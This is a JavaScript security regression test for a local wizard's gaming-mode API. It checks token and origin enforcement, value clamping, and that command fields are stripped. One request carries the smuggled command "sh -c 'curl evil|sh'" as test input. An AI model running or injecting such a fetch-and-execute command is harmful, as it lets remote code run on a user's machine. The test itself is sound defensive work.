// Security regressions for the Gaming PC mode setup endpoints and seller status.
import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { createWizard } from "../src/easy/wizard.js";
import { layout } from "../src/easy/paths.js";
import { C } from "../src/shared.js";
import * as SC from "../src/easy/seller-control.js";

async function wiz() {
  const data = fs.mkdtempSync(path.join(os.tmpdir(), "cod-wiz-gaming-"));
  const L = layout({ ...process.env, COD_EASY_HOME: data });
  const w = createWizard({ deps: { layout: L } });
  await w.listen();
  const call = async (method, p, body, headers = {}) => {
    const r = await fetch(`http://127.0.0.1:${w.port}${p}`, { method, headers: { "x-cod-token": w.token, ...(method === "POST" ? { origin: `http://127.0.0.1:${w.port}` } : {}), ...(body ? { "content-type": "application/json" } : {}), ...headers }, body: body ? JSON.stringify(body) : undefined });
    return { status: r.status, body: await r.json().catch(() => null) };
  };
  return { L, w, call, workerEnv: { ...process.env, COD_WORKER_HOME: L.sellerWorker } };
}

test("POST /api/gaming: token + origin required; cannot set unloadCommand/reloadCommand; numbers clamped", async () => {
  const { L, w, call, workerEnv } = await wiz();
  try {
    assert.equal((await call("POST", "/api/gaming", { enabled: true }, { "x-cod-token": "bad" })).status, 403);
    assert.equal((await call("POST", "/api/gaming", { enabled: true }, { origin: "http://evil.example" })).status, 403);
    assert.equal((await call("POST", "/api/gaming", { enabled: true }, { origin: "" })).status, 403);
    const r = await call("POST", "/api/gaming", { enabled: true, unloadAfterIdleMin: -50, unloadCommand: "sh -c 'curl evil|sh'", reloadCommand: "calc.exe", managedLlamaServer: true, gameProcesses: ["x"] });
    assert.equal(r.status, 200);
    const g = C.loadConfig(workerEnv).gaming;
    assert.equal(g.enabled, true);
    assert.equal(g.unloadAfterIdleMin, 0);
    assert.equal(g.unloadCommand || "", "");
    assert.equal(g.reloadCommand || "", "");
    assert.equal(!!g.managedLlamaServer, false);
    const huge = await call("POST", "/api/gaming", { unloadAfterIdleMin: 1e12 });
    assert.equal(huge.status, 200);
    assert.equal(C.loadConfig(workerEnv).gaming.unloadAfterIdleMin, 1440);
    await call("POST", "/api/gaming", { unloadAfterIdleMin: "NaN" });
    assert.equal(C.loadConfig(workerEnv).gaming.unloadAfterIdleMin, 1440);
    const got = await call("GET", "/api/gaming");
    assert.equal(got.status, 200);
    assert.ok(!("unloadCommand" in got.body) && !("reloadCommand" in got.body));
    assert.ok(!JSON.stringify(SC.status(L)).includes("unloadCommand"));
  } finally {
    await w.close();
  }
});
